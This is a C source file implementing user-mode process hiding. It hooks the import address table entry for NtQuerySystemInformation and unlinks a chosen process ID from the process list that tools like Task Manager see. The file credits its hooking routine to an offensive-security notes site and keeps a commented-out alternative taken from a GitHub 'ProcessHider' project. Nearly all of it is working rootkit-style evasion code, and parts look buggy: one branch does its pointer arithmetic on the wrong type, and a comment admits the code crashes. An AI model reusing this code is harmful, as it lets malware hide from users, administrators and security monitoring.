#include "HideProcess.h"
#include "NtQuerySystemInformation.h"

PFN_NtQuerySystemInformation g_pfnNtQuerySystemInformation = NULL;
HANDLE g_hTargetProcess = NULL;

HIDEPROCESSSTATUS
HideProcess(
	DWORD nProcessId
) 
{
	HIDEPROCESSSTATUS eStatus = HIDEPROCESSSTATUS_UNINITIALIZED;

	// Set the target process ID to hide
	g_hTargetProcess = (HANDLE)nProcessId;
	DEBUG_PRINT(L"Target process ID to hide: %d", nProcessId);

	// Hook IAT for NtQuerySystemInformation
	eStatus = HookIAT(TARGET_DLL, TARGET_HOOKED_FUNCTION, HookedNtQuerySystemInformation, (PVOID*)&g_pfnNtQuerySystemInformation);
	if (HIDEPROCESSSTATUS_SUCCESS != eStatus)
	{
		DEBUG_PRINT(L"Failed to hook IAT for NtQuerySystemInformation");
		goto lblCleanup;
	}

	eStatus = HIDEPROCESSSTATUS_SUCCESS;

lblCleanup:
	return eStatus;
}

HIDEPROCESSSTATUS
UnhookIAT(
	VOID
)
{
	HIDEPROCESSSTATUS eStatus = HIDEPROCESSSTATUS_UNINITIALIZED;

	eStatus = HookIAT(TARGET_DLL, TARGET_HOOKED_FUNCTION, g_pfnNtQuerySystemInformation, NULL);
	if (HIDEPROCESSSTATUS_SUCCESS != eStatus)
	{
		DEBUG_PRINT(L"Failed to unhook IAT for %s", TARGET_HOOKED_FUNCTION);
		goto lblCleanup;
	}

	eStatus = HIDEPROCESSSTATUS_SUCCESS;

lblCleanup:
	return eStatus;
}


HIDEPROCESSSTATUS
HookIAT(
	PSTR pszModuleName,
	PSTR pszFunctionName,
	PVOID pfnHook,
	PVOID* ppfnOriginal
)
{
	HIDEPROCESSSTATUS eStatus = HIDEPROCESSSTATUS_UNINITIALIZED;

	// CODE from Red Team Notes (https://www.ired.team/offensive-security/code-injection-process-injection/import-adress-table-iat-hooking)
	// BTW it may contain a bug, because the code crashes if you remove the added check for the library name...

	LPVOID imageBase = GetModuleHandleA(NULL);
	PIMAGE_DOS_HEADER dosHeaders = (PIMAGE_DOS_HEADER)imageBase;
	PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((DWORD_PTR)imageBase + dosHeaders->e_lfanew);

	PIMAGE_IMPORT_DESCRIPTOR importDescriptor = NULL;
	IMAGE_DATA_DIRECTORY importsDirectory = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
	importDescriptor = (PIMAGE_IMPORT_DESCRIPTOR)(importsDirectory.VirtualAddress + (DWORD_PTR)imageBase);
	LPCSTR libraryName = NULL;
	HMODULE library = NULL;
	PIMAGE_IMPORT_BY_NAME functionName = NULL;

	while (importDescriptor->Name != NULL)
	{
		libraryName = (LPCSTR)importDescriptor->Name + (DWORD_PTR)imageBase;
		library = LoadLibraryA(libraryName);
		if (library)
		{
			// CHANGE1: check if the library is the one we want to hook
			if (_stricmp(libraryName, pszModuleName) == 0) {

				PIMAGE_THUNK_DATA originalFirstThunk = NULL, firstThunk = NULL;
				originalFirstThunk = (PIMAGE_THUNK_DATA)((DWORD_PTR)imageBase + importDescriptor->OriginalFirstThunk);
				firstThunk = (PIMAGE_THUNK_DATA)((DWORD_PTR)imageBase + importDescriptor->FirstThunk);


				while (originalFirstThunk->u1.AddressOfData != NULL)
				{
					functionName = (PIMAGE_IMPORT_BY_NAME)((DWORD_PTR)imageBase + originalFirstThunk->u1.AddressOfData);
					// CHANGE2: compare function address
					if (_stricmp(functionName->Name, pszFunctionName) == 0)
					{
						DEBUG_PRINTA("Found %s in IAT of %s", pszFunctionName, libraryName);
						SIZE_T bytesWritten = 0;
						DWORD oldProtect = 0;
						VirtualProtect((LPVOID)(&firstThunk->u1.Function), 8, PAGE_READWRITE, &oldProtect);

						// CHANGE3: swap original address with address of hooked function
						if (ppfnOriginal)
						{
							*ppfnOriginal = (PVOID)firstThunk->u1.Function;
						}
						firstThunk->u1.Function = (DWORD_PTR)pfnHook;
					}
					++originalFirstThunk;
					++firstThunk;
				}
			}
		}

		importDescriptor++;
	}

	// _END of CODE from Red Team Notes

	eStatus = HIDEPROCESSSTATUS_SUCCESS;

lblCleanup:
	return eStatus;
}

NTSTATUS
NTAPI
HookedNtQuerySystemInformation(
	IN SYSTEM_INFORMATION_CLASS SystemInformationClass,
	OUT PVOID               SystemInformation,
	IN ULONG                SystemInformationLength,
	OUT PULONG              ReturnLength
)
{
	NTSTATUS ntStatus = 0;
	PSYSTEM_PROCESS_INFORMATION pspiCurrentProcess = NULL;
	PSYSTEM_PROCESS_INFORMATION pspiPrevProcess = NULL;
	PSYSTEM_PROCESS_INFORMATION pBuffer = NULL;
	

	// allocate memory for the original process information
	pBuffer = (PSYSTEM_PROCESS_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, SystemInformationLength);
	if (NULL == pBuffer)
	{
		DEBUG_PRINT(L"Failed to allocate memory for process information");
		ntStatus = STATUS_NO_MEMORY;
		goto lblCleanup;
	}

	ntStatus = g_pfnNtQuerySystemInformation(SystemInformationClass, pBuffer, SystemInformationLength, ReturnLength);

	if ((SystemProcessInformation != SystemInformationClass) ||
		(0 != ntStatus)) 
	{
		goto lblCleanup;
	}

	// We need to hide the process
	pspiCurrentProcess = (PSYSTEM_PROCESS_INFORMATION)pBuffer;

	// If it's the first process in the list, copy the buffer from the second process
	// Although the first process is usually the System Idle Process...
	//if (!lstrcmpiW(pspiCurrentProcess->ImageName.Buffer, L"Notepad.exe"))
	if (pspiCurrentProcess->UniqueProcessId == g_hTargetProcess)
	{
		// Found the target process
		DEBUG_BEEP(); // Beep to indicate that the target process is being hidden
		memcpy(SystemInformation, pspiCurrentProcess + pspiCurrentProcess->NextEntryOffset, SystemInformationLength - sizeof(SYSTEM_PROCESS_INFORMATION));
		goto lblCleanup;
	}

	//// It's not the first, we need to iterate throught the list
	pspiPrevProcess = pspiCurrentProcess;
	pspiCurrentProcess = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)pspiCurrentProcess + pspiCurrentProcess->NextEntryOffset);
	
	while (0 != pspiPrevProcess->NextEntryOffset)
	{
		
		//if (!lstrcmpiW(pspiCurrentProcess->ImageName.Buffer, L"Notepad.exe"))
		if (pspiCurrentProcess->UniqueProcessId == g_hTargetProcess)
		{
			// Found the target process
			DEBUG_BEEP(); // Beep to indicate that the target process is being hidden
			
			// Skip the target process in the linked list
			if (0 == pspiCurrentProcess->NextEntryOffset) 
			{
				// If it's the last process in the list, set the NextEntryOffset of the previous process to 0
				pspiPrevProcess->NextEntryOffset = 0;
			}
			else
			{
				// Otherwise, add the NextEntryOffset of the current process to the NextEntryOffset of the previous process to skip it
				pspiPrevProcess->NextEntryOffset += pspiCurrentProcess->NextEntryOffset;
			}

			// Clean the memory of the current process to hide it
			memset(pspiCurrentProcess, 0, sizeof(SYSTEM_PROCESS_INFORMATION));

			// Continue iterating throught the list
			pspiPrevProcess = pspiPrevProcess; // stays the same because we just removed the current process
			pspiCurrentProcess = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)pspiPrevProcess + pspiPrevProcess->NextEntryOffset);
		}
		else 
		{
			pspiPrevProcess = pspiCurrentProcess;
			pspiCurrentProcess = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)pspiCurrentProcess + pspiCurrentProcess->NextEntryOffset);
		}
	}

lblCleanup:
	// Copy results to output buffer
	if (NULL != pBuffer) {
		memcpy(SystemInformation, pBuffer, SystemInformationLength);
		HeapFree(GetProcessHeap(), 0, pBuffer);
	}
	return ntStatus;
}

// Alternative implementation of HookedNtQuerySystemInformation without allocating a new buffer and copying the results at the end
// source: https://github.com/kernelm0de/ProcessHider/blob/master/ProcessHider/main.cpp
//NTSTATUS
//NTAPI
//HookedNtQuerySystemInformation(
//	IN SYSTEM_INFORMATION_CLASS SystemInformationClass,
//	OUT PVOID               SystemInformation,
//	IN ULONG                SystemInformationLength,
//	OUT PULONG              ReturnLength
//)
//{
//	NTSTATUS stat = g_pfnNtQuerySystemInformation(
//		SystemInformationClass,
//		SystemInformation,
//		SystemInformationLength,
//		ReturnLength);
//
//	if (SystemProcessInformation == SystemInformationClass && stat == 0)
//	{
//		PSYSTEM_PROCESS_INFORMATION prev = (PSYSTEM_PROCESS_INFORMATION)SystemInformation;
//		PSYSTEM_PROCESS_INFORMATION curr = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)prev + prev->NextEntryOffset);
//
//		while (prev->NextEntryOffset != NULL) {
//
//			if (!lstrcmpiW(curr->ImageName.Buffer, L"Notepad.exe")) {
//				if (curr->NextEntryOffset == 0) {
//					prev->NextEntryOffset = 0;
//				}
//				else {
//					prev->NextEntryOffset += curr->NextEntryOffset;
//				}
//				curr = prev;
//			}
//			prev = curr;
//			curr = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)curr + curr->NextEntryOffset);
//		}
//	}
//
//	return stat;
//}


